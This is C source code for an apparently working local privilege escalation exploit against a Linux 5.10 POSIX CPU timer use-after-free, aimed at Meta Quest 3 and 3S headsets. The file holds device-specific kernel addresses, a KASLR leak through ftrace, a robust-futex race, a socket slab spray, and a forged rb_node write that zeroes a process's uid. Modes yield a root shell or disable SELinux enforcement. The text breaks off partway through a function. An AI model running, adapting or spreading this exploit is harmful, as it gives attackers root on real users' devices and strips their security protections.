/*
 * SPDX-License-Identifier: MIT
 *
 * CVE-2026-98260 - posix cpu timers: unprivileged uid-0 shell
 * Port targets: Meta Quest 3 (eureka) and Quest 3S (panther), HorizonOS 2.10.0
 *               kernel 5.10.252-g6deb404545b9 or 5.10.252-g5f77d6a0d7d3,
 *               Android 14, 6 CPUs
 *
 * The bug is the 5.10 begin_new_exec() ordering: after de_thread() the exec
 * can still abort at exec_mmap() (old_mm->core_state).  begin_new_exec()
 * then skips posix_cpu_timers_exit()/exit_itimers(), but do_exit()'s
 * exit_itimers() still frees every k_itimer.  posix_cpu_timer_del() cannot
 * find the task any more (it.cpu.pid still names the pre-de_thread tid), so
 * it never dequeues the armed per-thread timer and never notices.  The
 * queued rb_node now lives in a freed posix_timers_cache object.
 * release_task() -> __exit_signal() -> posix_cpu_timers_exit() walks that
 * stale timerqueue and rb_erase() writes through our forged node.
 *
 * This port modifies a real cred in place.  A child execs this binary and
 * blocks.  The parent then traces exactly one setuid(getuid()) in that
 * child; __sys_setuid() always calls prepare_creds() and commit_creds()
 * installs the result, so the single cred_jar allocation seen in the trace
 * is the live current->cred and its address is taken from the kmem event.
 * The exec-abort victim is a second process whose
 * CLOCK_THREAD_CPUTIME_ID timer is armed and then freed while still
 * queued.  We reclaim its 8 KB slab with AF_UNIX socket sends carrying a
 * forged rb_node, then reap the victim.  rb_erase() runs
 *
 *     *(u64 *)(cred + 8) = 0        (uid and gid of the exec'd child)
 *
 * With cred->uid now zero the child calls setuid(0): the kernel accepts it
 * because kuid == old->uid, and sets euid/fsuid/suid to 0.  cred ==
 * real_cred stays true, the SELinux blob stays valid, and execve() of
 * /system/bin/sh copies the cred through the normal commit_creds path.
 * The resulting task is uid 0 inside u:r:shell:s0 with the exec capability
 * fixup (bounding set only); it owns root files by DAC but has no
 * CAP_DAC_OVERRIDE.  It is not unrestricted system root.
 *
 * The abort is made reliable on 5.10 by a 2048-entry robust futex list:
 * exec_mm_release() -> futex_exec_release() -> exit_robust_list() walks it
 * between de_thread() and exec_mmap()'s core_state check, which gives a
 * CLONE_VM sibling that faults on the shared mm time to run
 * do_coredump()/coredump_wait() and set core_state.  5.10 has no
 * mmap_read_lock_killable() here, so the 6.12 mprotect-locker trick alone
 * does not work; the robust list supplies the delay.
 *
 * Modes:
 *   (default) drop into an interactive root shell, then clear SELinux enforcing
 *   se        only clear SELinux enforcing state (permissive), no cred write
 *   shell     interactive root shell
 *   verify    zero uid, setuid(0), print id and SELinux context
 *   leak      leak and print the target cred address, do not plant
 *   ids       probe trace event ids and identify the timer/cred slabs
 *
 * Build (API 34; API 21 fails TLS alignment for -static):
 *   aarch64-linux-android34-clang -static -O2 -Wall -pthread \
 *       -DTARGET_EUREKA  -o Lantern-3  timer_clean.c
 *   aarch64-linux-android34-clang -static -O2 -Wall -pthread \
 *       -DTARGET_PANTHER -o Lantern-3s timer_clean.c
 *
 * On any unverified state the process parks without reaping.  A failed
 * plant leaves a zombie behind; never reap it after the timer was armed.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <stddef.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/utsname.h>

/*
 * One source, two device builds.  The primitive and every struct layout are
 * shared; only the three image addresses move between eureka (Quest 3) and
 * panther (Quest 3S) on HorizonOS 2.10.  Addresses below were read from each
 * device's own vmlinux with llvm-nm:
 *
 *   eureka  do_timer_create 0xffffffc0082bc7cc + 0x94 = 0xffffffc0082bc860
 *   panther do_timer_create 0xffffffc0082bc69c + 0x94 = 0xffffffc0082bc730
 *
 * Build with -DTARGET_EUREKA or -DTARGET_PANTHER.  The default stays eureka
 * so existing build lines keep producing the verified Quest 3 binary.
 */
#if !defined(TARGET_EUREKA) && !defined(TARGET_PANTHER)
#define TARGET_EUREKA 1
#endif
#if defined(TARGET_EUREKA) && defined(TARGET_PANTHER)
#error "build one target at a time: TARGET_EUREKA or TARGET_PANTHER"
#endif

#if defined(TARGET_PANTHER)
#define TARGET_NAME  "panther"
#define TARGET_LABEL "Quest 3S"
#define TARGET_BUILD "4183210021300610"
#define TARGET_BUILD_ALT "4183210012200610"
#define TARGET_KERNEL "5.10.252-g6deb404545b9"
#define TARGET_KERNEL_ALT "5.10.252-g5f77d6a0d7d3"
#else
#define TARGET_NAME  "eureka"
#define TARGET_LABEL "Quest 3"
#define TARGET_BUILD "53145330026600520"
#define TARGET_BUILD_ALT "53145330033300520"
#define TARGET_KERNEL "5.10.252-g6deb404545b9"
#define TARGET_KERNEL_ALT "5.10.252-g5f77d6a0d7d3"
#endif

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define SOCKBUF 8192
#define SPRAY_SOCKS 2048
#define SPRAY_THREADS 4
#define ROBUST_ENTRIES 2048
#define HELPER_STACK (1 << 20)
#define PAGE 4096UL

/* kmem_cache_alloc(..., bytes_req, bytes_alloc) observed on this build. */
#define TIMER_ALLOC 0x108ULL
#define CRED_REQ    0xa8ULL
#define CRED_ALLOC  0xc0ULL
/* struct k_itimer.it.cpu.node offset inside the 0x108-byte object. */
#define NODE_OFF    0x78ULL
/* struct cred: atomic_long_t usage at +0, kuid_t uid at +8, kgid_t gid +12. */
#define CRED_UID_OFF 8ULL

/*
 * Link-time (pre-KASLR) addresses, selected per device below
 * (kernel 5.10.252-g6deb404545b9 from build 53145330026600520; the 5f77
 *  OTA image has the same addresses).
 *
 * LINK_TIMER_SITE is do_timer_create+0x94, the kzalloc() of struct k_itimer
 * that timer_create() performs.  The kmem trace records its runtime address,
 * and a 2 MB aligned KASLR slide preserves its low 21 bits.  Subtracting the
 * link-time address therefore recovers the slide for the current boot.
 */
#if defined(TARGET_PANTHER)
#define LINK_TIMER_SITE    0xffffffc0082bc730ULL
#else
#define LINK_TIMER_SITE    0xffffffc0082bc860ULL
#endif
#if defined(TARGET_PANTHER)
#define LINK_SELINUX_STATE 0xffffffc00a9431d8ULL /* struct selinux_state, .bss */
#else
#define LINK_SELINUX_STATE 0xffffffc00a9531d8ULL /* struct selinux_state, .bss */
#endif

/*
 * Harmless, observable image-data symbol used only to prove that the derived
 * slide is valid for .data/.bss as well as .text:
 *   int sysctl_perf_event_paranoid (currently -1; becomes 0 after the write)
 * It lives in .data, is writable by its sysctl handler, and zeroing it (plus
 * the adjacent perf_event_mlock int) cannot damage the kernel.
 */
#if defined(TARGET_PANTHER)
#define LINK_PERF_PARANOID 0xffffffc00a6ea208ULL
#else
#define LINK_PERF_PARANOID 0xffffffc00a6fa208ULL
#endif

/* KASLR sanity window for arm64 VA_BITS=39: offset = 2^36 + (seed & mask). */
#define KASLR_MIN 0x1000000000ULL
#define KASLR_MAX 0x3000000000ULL
#define KASLR_ALIGN 0x200000ULL

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct ev {
    unsigned type;
    int pid;
    unsigned long long site, ptr, req, alloc;
    unsigned long long pfn;
    unsigned order;
    unsigned gfp;
    unsigned long long tstamp;
};

struct child_report {
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_exec_tid, g_target_tgid;
static _Atomic int g_burst, g_stop_spray;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_timer_site;
static unsigned long long g_slide;
/* Set only when uname -r matches one of the calibrated kernel images this
 * binary carries (the original build and the 5f77 OTA build, which was
 * symbol-verified to have identical addresses). A different kernel release
 * is refused before the exploit starts. */
static int g_build_verified;
static unsigned g_timer_low21;
static unsigned g_cred_low21;
static int g_held;
/*
 * Value placed in the forged rb_node's __rb_parent_color.  rb_erase()'s
 * left-only branch copies this value into rb_left (our write target), so
 * it selects what gets written: 0 for a NULL store, 1 to write a single
 * 0x01 byte at the target (parent is still NULL because pc & ~3 == 0).
 */
static unsigned long long g_plant_pc;
/*
 * When g_pc_delta_mode is set, run_plant() ignores the caller's g_plant_pc
 * and instead writes (slab_base + g_pc_delta), where slab_base is derived
 * from this plant's own freed slab.  That keeps rb_erase's parent+8 /
 * parent+16 side effects inside the very payload buffer we just sprayed.
 */
static int g_pc_delta_mode;
static unsigned long long g_pc_delta;
/*
 * EXPERIMENTAL / DO NOT ENABLE.  When set, build_zero() puts the write
 * target in the forged node's rb_right (offset +8) instead of rb_left
 * (+0x10), leaving rb_left NULL, so rb_erase()'s first branch stores the
 * raw pc.  That would preserve CAP_CHOWN/CAP_DAC_OVERRIDE, but two
 * on-device attempts (2026-12-05) panicked the kernel and rebooted the
 * headset immediately after the plant, before the child was reaped.
 * The default is 0; `rchild` is refused below.
 */
static int g_rb_right;
/* Opt-in from argv; only the cap_inheritable/cap_permitted writes use it. */
static int g_rchild_opt;

static unsigned g_ev_kmem_alloc, g_ev_page_alloc, g_ev_page_free;

static void logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    fflush(stdout);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    int r;

    if (fd < 0)
        return -1;
    r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}

static void pin(int cpu)
{
    cpu_set_t set;

    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;

    memcpy(&v, b + o, 4);
    return v;
}

static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;

    memcpy(&v, b + o, 8);
    return v;
}

static long now_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    logf("PARKED=1\n");
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    for (;;)
        pause();
}

/* ------------------------------------------------------------------ */
/* trace plumbing                                                      */
/* ------------------------------------------------------------------ */

static void trig(const char *cmd)
{
    wr(TR "/events/kmem/rss_stat/trigger", cmd);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    int fd;

    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}

static void reset_trace(void)
{
    int fd = open(TR "/trace", O_WRONLY | O_TRUNC);

    if (fd >= 0)
        close(fd);
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
}

static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    reset_trace();
    wr(TR "/tracing_on", "1");
}

static void trace_stop(void)
{
    wr(TR "/tracing_on", "0");
}

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    int fd;

    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

/*
 * Parse ftrace ring pages.  Header: commit at +8, entries at +16.
 * Each entry begins with a 4-byte type_len header (tl = low 5 bits).
 * For 5.10 kmem_cache_alloc the payload is:
 *   +0 type/flags/preempt/pid, +8 call_site, +16 ptr, +24 bytes_req,
 *   +32 bytes_alloc, +40 gfp
 * For mm_page_alloc/mm_page_free:
 *   +0 type..., +8 pfn, +16 order (u32), +20 gfp (u32), +24 migratetype.
 */
static int parse_events(const unsigned char *b, size_t n, struct ev *out, int max)
{
    int cnt = 0;

    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        unsigned long long ts = u64(b, base);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + PAGE)
            end = base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + u32(b, o + 4);
                ts += ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 30) {
                total = 8;
                ts = ((unsigned long long)u32(b, o + 4) << 27) | td;
            } else if (tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(b, o + 4);
                data = 1;
                ts += td;
            } else {
                total = 4 + tl * 4;
                data = 1;
                ts += td;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 28 <= end && cnt < max) {
                unsigned type = u32(b, p) & 0xffff;

                if (type == g_ev_kmem_alloc) {
                    struct ev *e = &out[cnt++];

                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                    e->site = u64(b, p + 8);
                    e->ptr = u64(b, p + 16);
                    e->req = u64(b, p + 24);
                    e->alloc = u64(b, p + 32);
                } else if (type == g_ev_page_alloc || type == g_ev_page_free) {
                    struct ev *e = &out[cnt++];

                    e->type = type;
                    e->tstamp = ts;
                    memcpy(&e->pid, b + p + 4, 4);
                    e->pfn = u64(b, p + 8);
                    e->order = u32(b, p + 16);
                    e->gfp = u32(b, p + 20);
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return cnt;
}

/*
 * enable_event/disable_event triggers force the event on/off; a leading '!'
 * only removes the trigger text, it does not undo the forced state.  So each
 * transition first removes the opposite trigger, then installs its own.
 */
static void set_event(const char *name, int on)
{
    char cmd[128];

    snprintf(cmd, sizeof(cmd), "!%s_event:kmem:%s\n",
             on ? "disable" : "enable", name);
    trig(cmd);
    snprintf(cmd, sizeof(cmd), "%s_event:kmem:%s\n",
             on ? "enable" : "disable", name);
    trig(cmd);
}

static void enable_exploit_events(void)
{
    set_event("kmem_cache_alloc", 1);
    set_event("mm_page_alloc", 1);
    set_event("mm_page_free", 1);
}

static void gen_timers(void)
{
    struct sigevent ev;

    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < 32; i++) {
        timer_t t;

        if (timer_create(CLOCK_MONOTONIC, &ev, &t) == 0)
            timer_delete(t);
    }
}

static void gen_pages(void)
{
    size_t len = 16UL << 20;
    unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < len; i += PAGE)
        p[i] = 1;
    munmap(p, len);
}

/*
 * Event ids are per-boot and the tracefs id/format files are unreadable, so
 * infer them from the payload.  Entry sizes observed on 5.10 (ring header
 * included, 8-byte aligned): kmem_cache_alloc 52, mm_page_alloc 36,
 * mm_page_free 28.
 */
#define SZ_KMEM_ALLOC 52u
#define SZ_PAGE_ALLOC 36u
#define SZ_PAGE_FREE  28u

struct type_stat {
    unsigned type;
    int count;
    unsigned total;
};

static int collect_types(const unsigned char *b, size_t n,
                         struct type_stat *st, int max)
{
    int cnt = 0;

    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + PAGE)
            end = base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!(hdr >> 5))
                    break;
                total = 4 + u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(b, o + 4);
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            if (total < 4)
                break;
            if (data && o + 4 + 4 <= end) {
                unsigned type = u32(b, o + 4) & 0xffff;
                int i;

                for (i = 0; i < cnt; i++)
                    if (st[i].type == type) {
                        st[i].count++;
                        break;
                    }
                if (i == cnt && cnt < max) {
                    st[cnt].type = type;
                    st[cnt].count = 1;
                    st[cnt].total = (unsigned)total;
                    cnt++;
                }
            }
            o += total;
        }
    }
    return cnt;
}

static unsigned find_timer_type(const unsigned char *b, size_t n)
{
    unsigned t[16];
    int c[16], nt = 0;
    unsigned best = 0;
    int bc = 0;

    for (size_t base = 0; base + PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + PAGE)
            end = base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(b, o), tl = hdr & 31;
            size_t total;

            if (tl == 29) {
                if (!(hdr >> 5))
                    break;
                total = 4 + u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(b, o + 4);
            } else {
                total = 4 + tl * 4;
            }
            if (total < 4)
                break;
            if (tl >= 1 && tl <= 28 && total == SZ_KMEM_ALLOC &&
                o + 44 <= end) {
                size_t p = o + 4;

                if (u64(b, p + 24) == TIMER_ALLOC &&
                    u64(b, p + 32) == TIMER_ALLOC) {
                    unsigned type = u32(b, p) & 0xffff;
                    int i;

                    for (i = 0; i < nt; i++)
                        if (t[i] == type) {
                            c[i]++;
                            break;
                        }
                    if (i == nt && nt < 16) {
                        t[nt] = type;
                        c[nt] = 1;
                        nt++;
                    }
                }
            }
            o += total;
        }
    }
    for (int i = 0; i < nt; i++)
        if (c[i] > bc) {
            bc = c[i];
            best = t[i];
        }
    logf("[ids] timer event candidate=%u count=%d\n", best, bc);
    return bc >= 4 ? best : 0;
}

static unsigned find_page_type(const unsigned char *b, size_t n, unsigned want)
{
    struct type_stat st[64];
    int cnt = collect_types(b, n, st, 64);
    unsigned best = 0;
    int bc = 0;

    for (int i = 0; i < cnt; i++)
        if (st[i].total == want && st[i].count > bc) {
            bc = st[i].count;
            best = st[i].type;
        }
    logf("[ids] size=%u -> type=%u count=%d\n", want, best, bc);
    return bc >= 8 ? best : 0;
}

static int discover_event_ids(void)
{
    unsigned char *buf = malloc(16UL << 20);
    long n;

    if (!buf)
        return -1;

    /* Best effort: silence the high-frequency caches we do not use. */
    set_event("kmalloc", 0);
    set_event("kmalloc_node", 0);
    set_event("kmem_cache_free", 0);
    enable_exploit_events();

    /*
     * The first trace pass after a fresh boot is often empty on this build
     * (the per-cpu ring/enable pipeline appears to need a warm-up), so retry
     * the timer-id probe a few times instead of failing the whole run.
     */
    g_ev_kmem_alloc = 0;
    for (int probe = 0; probe < 6 && !g_ev_kmem_alloc; probe++) {
        trace_start();
        gen_timers();
        gen_timers();
        usleep(20000 + (useconds_t)probe * 10000);
        trace_stop();
        n = read_cpu(g_cpu, buf, 16UL << 20);
        g_ev_kmem_alloc = n > 0 ? find_timer_type(buf, (size_t)n) : 0;
    }

    trace_start();
    gen_pages();
    usleep(20000);
    trace_stop();
    n = read_cpu(g_cpu, buf, 16UL << 20);
    g_ev_page_alloc = n > 0 ? find_page_type(buf, (size_t)n, SZ_PAGE_ALLOC) : 0;
    g_ev_page_free = n > 0 ? find_page_type(buf, (size_t)n, SZ_PAGE_FREE) : 0;

    free(buf);
    if (!g_ev_kmem_alloc || !g_ev_page_alloc || !g_ev_page_free ||
        g_ev_page_alloc == g_ev_page_free) {
        logf("[-] event id discovery failed (kmem=%u alloc=%u free=%u)\n",
             g_ev_kmem_alloc, g_ev_page_alloc, g_ev_page_free);
        return -1;
    }
    logf("[ids] kmem_alloc=%u page_alloc=%u page_free=%u\n",
         g_ev_kmem_alloc, g_ev_page_alloc, g_ev_page_free);
    return 0;
}

/* ------------------------------------------------------------------ */
/* base calibration                                                    */
/* ------------------------------------------------------------------ */

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

/*
 * Create SIGEV_NONE timers and pair each posix_timers_cache slab with the
 * recent order-1 page allocations.  A slab's own creating page alloc is still
 * in the rolling window, so slab_vaddr - (pfn << 12) equals the linear-map
 * base for most objects; unrelated pairs scatter.  This is the reference
 * algorithm, which measured 838 true hits versus 31 for the runner-up.
 */
#define RECENT_PFNS 64
#define BASE_BUCKETS 1024

static unsigned long long calib_pass(int nt, unsigned char *raw,
                                     struct ev *evs, int *outc)
{
    unsigned long long recent[RECENT_PFNS];
    unsigned long long hist[BASE_BUCKETS];
    int hcnt[BASE_BUCKETS];
    int rn = 0, hc = 0, made = 0;
    unsigned long long unit_site = 0;
    long n;
    int c;

    memset(hcnt, 0, sizeof(hcnt));
    trace_start();
    for (int i = 0; i < nt; i++) {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    c = n > 0 ? parse_events(raw, (size_t)n, evs, 300000) : 0;

    for (int i = 0; i < c; i++) {
        if (evs[i].type == g_ev_page_alloc && evs[i].order == 1) {
            if (rn < RECENT_PFNS) {
                recent[rn++] = evs[i].pfn;
            } else {
                memmove(recent, recent + 1,
                        (RECENT_PFNS - 1) * sizeof(recent[0]));
                recent[RECENT_PFNS - 1] = evs[i].pfn;
            }
            continue;
        }
        if (evs[i].type != g_ev_kmem_alloc)
            continue;
        if (evs[i].pid != (int)getpid())
            continue;
        if (evs[i].req != TIMER_ALLOC || evs[i].alloc != TIMER_ALLOC)
            continue;
        if (!unit_site)
            unit_site = evs[i].site;
        else if ((evs[i].site & 0x1fffff) !=
                 (unit_site & 0x1fffff))
            continue;
        {
            unsigned long long slab = evs[i].ptr & ~0x1fffULL;

            for (int j = 0; j < rn; j++) {
                unsigned long long base = slab - (recent[j] << 12);
                int k;

                for (k = 0; k < hc; k++)
                    if (hist[k] == base) {
                        hcnt[k]++;
                        break;
                    }
                if (k == hc && hc < BASE_BUCKETS) {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }

    unsigned long long best = 0;
    int bestc = 0;

    for (int k = 0; k < hc; k++)
        if (hcnt[k] > bestc) {
            bestc = hcnt[k];
            best = hist[k];
        }
    if (unit_site)
        g_timer_low21 = (unsigned)(unit_site & 0x1fffff);
    if (unit_site)
        g_timer_site = unit_site;
    logf("[base] pass nt=%d made=%d best=%#llx count=%d low21=%#x site=%#llx\n",
         nt, made, best, bestc, g_timer_low21, g_timer_site);
    *outc = bestc;
    return best;
}

static unsigned long long calibrate_base(unsigned char *raw, struct ev *evs)
{
    int bc = 0;
    unsigned long long best = calib_pass(512, raw, evs, &bc);
    unsigned long long b2;
    int bc2 = 0;

    if (bc >= 64)
        return best;
    b2 = calib_pass(1536, raw, evs, &bc2);
    if (bc2 > bc) {
        best = b2;
        bc = bc2;
    }
    return bc >= 32 ? best : 0;
}

/* ------------------------------------------------------------------ */
/* robust-list abort trigger                                           */
/* ------------------------------------------------------------------ */

struct rlist {
    struct rlist *next;
    uint32_t futex;
} __attribute__((aligned(16)));
struct rhead {
    struct rlist *next;
    long futex_offset;
    struct rlist *pending;
};
static struct rlist g_rent[ROBUST_ENTRIES];
static struct rhead g_rhead;

static void robust_setup(void)
{
    for (int i = 0; i < ROBUST_ENTRIES; i++) {
        g_rent[i].next = (i + 1 < ROBUST_ENTRIES)
                             ? &g_rent[i + 1]
                             : (struct rlist *)&g_rhead.next;
        g_rent[i].futex = (uint32_t)atomic_load(&g_target_tgid);
    }
    g_rhead.next = &g_rent[0];
    g_rhead.futex_offset = (long)offsetof(struct rlist, futex);
    g_rhead.pending = NULL;
}

static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);

    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static int coredump_fn(void *x)
{
    int tid, tgid;

    (void)x;
    pin(0);
    while (!(tid = atomic_load(&g_exec_tid)))
        sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;) {
        long r = syscall(SYS_tgkill, tgid, tid, 0);

        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    /* Fatal fault on the shared mm: coredump_wait() sets core_state and
     * zaps every task still using this mm. */
    *(volatile int *)(uintptr_t)0 = 1;
    for (;;)
        pause();
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = { (char *)"", NULL };
    char *const envp[] = { NULL };

    (void)x;
    pin(g_cpu);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    syscall(SYS_set_robust_list, &g_rhead, sizeof(g_rhead));

    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++) {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;

        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);

        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Give the CLONE_VM sibling time to start polling for ESRCH. */
    for (volatile unsigned long i = 0; i < 2000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    struct rlimit rl = { 0, 0 };

    atomic_store(&g_target_tgid, (int)getpid());
    pin(g_cpu);
    setrlimit(RLIMIT_CORE, &rl);
    robust_setup();
    if (spawn_vm_helper(coredump_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

/* ------------------------------------------------------------------ */
/* spray + plant                                                       */
/* ------------------------------------------------------------------ */

static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = { -1, -1, -1, -1, -1, -1, -1, -1 };

struct spray_arg {
    unsigned char *payload;
    int sock_first, sock_count, cpu;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
    logf("[spray] sockets=%d\n", g_pool_n);
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++) {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap) {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    pin(a->cpu);
    while (!atomic_load(&g_burst))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < 8000) {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

static void build_zero(unsigned char *buf, size_t off, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    /*
     * The forged node lives at the stale node offset.  rb_erase()'s
     * left-only branch (rb_right == NULL) copies __rb_parent_color into
     * rb_left, so this is a write-what-where: the value written is
     * g_plant_pc and the address is `target`.  With g_plant_pc == 0 it is
     * an 8-byte NULL store (verified on-device against
     * sysctl_perf_event_paranoid).  With g_plant_pc == 1 the low bit sets
     * the colour and `pc & ~3` is still NULL, so the same path safely
     * writes 0x0000000000000001.
     */
    *(unsigned long long *)(buf + off) = g_plant_pc;
    if (g_rb_right)
        *(unsigned long long *)(buf + off + 8) = target;
    else
        *(unsigned long long *)(buf + off + 0x10) = target;
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = { .tv_nsec = 10000000 };

    for (int i = 0; i < 800; i++) {
